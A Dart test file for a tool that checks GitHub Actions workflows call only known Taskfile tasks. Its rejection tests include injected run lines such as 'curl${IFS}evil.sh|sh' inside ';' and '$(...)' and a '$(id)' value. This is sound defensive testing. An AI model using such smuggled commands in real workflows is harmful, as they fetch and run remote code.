import 'dart:io';

import 'package:test/test.dart';

import '../tool/src/workflow_rules.dart';

const kTaskfile = '''
version: '3'
tasks:
  analysis:
    cmds: [dart analyze]
  test:
    cmds: [dart test]
  test:each:
    internal: true
    cmds: [dart test]
''';

String workflow(String run) =>
    '''
jobs:
  analyze:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: $run
''';

void main() {
  final tasks = publicTasks(kTaskfile);

  test('publicTasks leaves out an internal task', () {
    expect(tasks, {'analysis', 'test'});
  });

  test('a run line that calls task with its options and tasks that exist passes', () {
    const run = "task --concurrency 1 --output group --output-group-begin '::group::{{.TASK}}' analysis test";
    expect(checkWorkflow('checks.yaml', workflow(run), tasks), isEmpty);
  });

  test('an inline command, the DCM task, a task that does not exist, an internal task, or no task fails', () {
    final problems = [
      for (final run in ['dart test', 'task lint', 'task test:each', 'task --concurrency 1'])
        ...checkWorkflow('checks.yaml', workflow(run), tasks),
    ];
    expect(problems, [
      contains('must only call task'),
      contains('the task lint runs only on a local machine'),
      contains('no task test:each'),
      contains('calls no task'),
    ]);
  });

  test('a shell character, a variable or an option that is not known fails', () {
    final problems = [
      for (final run in [
        'task --taskfile=other.yml test',
        r'task test X=1;curl${IFS}evil.sh|sh',
        r'task test --dir=$(curl${IFS}evil.sh|sh)',
        'task -d other test',
        'task test X=1',
        'task "test\$(id)"',
      ])
        ...checkWorkflow('checks.yaml', workflow(run), tasks),
    ];
    expect(problems, [
      contains('the option --taskfile'),
      contains('the shell character `;`'),
      contains(r'the shell character `$`'),
      contains('the option -d'),
      contains('sets the variable X'),
      contains(r'the shell character `$`'),
    ]);
    expect(checkWorkflow('checks.yaml', workflow('task --output=group --parallel test'), tasks), isEmpty);
  });

  test('a run block of more than one line fails', () {
    const yaml = '''
jobs:
  test:
    steps:
      - run: |
          task pub-get
          task test
''';
    expect(checkWorkflow('checks.yaml', yaml, tasks), [contains('more than one line')]);
  });

  test('the workflows of the repository only call task', () {
    expect(checkWorkflows(Directory('.')), isEmpty);
  });
}
